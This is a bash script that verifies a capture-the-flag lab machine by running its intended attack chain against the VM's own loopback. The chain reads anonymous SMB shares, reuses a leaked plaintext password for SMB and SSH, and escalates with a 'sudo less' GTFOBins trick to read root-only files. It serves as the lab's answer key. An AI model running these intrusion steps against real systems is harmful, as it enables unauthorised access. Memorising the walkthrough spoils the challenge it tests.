#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/SMB-port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
set -euo pipefail
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2211
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Reception2024!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'domainzero-noob-reception:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

# Make sure the guest has smbclient to test against its own loopback.
SSH "command -v smbclient >/dev/null 2>&1 || sudo apt-get install -y -qq smbclient >/dev/null 2>&1"

echo "== Flag 1-2: guest (anonymous) reception share =="
SSH "smbclient -N //localhost/reception -c 'get welcome.txt /tmp/welcome.txt; get staff_directory.txt /tmp/staff.txt'" >/dev/null
F1=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/welcome.txt")
check 1 "$F1"
F2=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/staff.txt")
check 2 "$F2"

echo "== Flag 3-4: unlisted ops-archive share, still anonymous =="
SSH "smbclient -N //localhost/ops-archive -c 'get readme.txt /tmp/readme.txt; get backup_svc_config.xml.bak /tmp/backup.xml'" >/dev/null
F3=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/readme.txt")
check 3 "$F3"
F4=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/backup.xml")
check 4 "$F4"

echo "== Flag 5: secure-ops share, gated on the leaked svc_helpdesk credential =="
SSH "smbclient -U svc_helpdesk%$SVC_PASSWORD //localhost/secure-ops -c 'get internal_memo.txt /tmp/memo.txt'" >/dev/null
F5=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/memo.txt")
check 5 "$F5"

echo "== Flag 6-7: SSH foothold with the same reused credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_helpdesk@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_helpdesk@localhost cat notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'less' GTFOBins escape =="
# less -F (quit-if-one-screen) makes a non-interactive, non-pty 'sudo
# less FILE' behave as a direct root-privileged file read -- the real,
# simplest form of this GTFOBins entry (the fuller interactive '!shell'
# escape needs a real pty and isn't needed here since the goal is
# reading specific files, not an arbitrary shell).
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_helpdesk@localhost 'sudo less -F /var/log/secure_ops.log'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flag 9-10: the same 'less' escape, reading root's own files =="
ROOT_OUT=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_helpdesk@localhost 'sudo less -F /root/decommission_notes.txt /root/root.txt'")
F9=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 1p)
F10=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 2p)
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
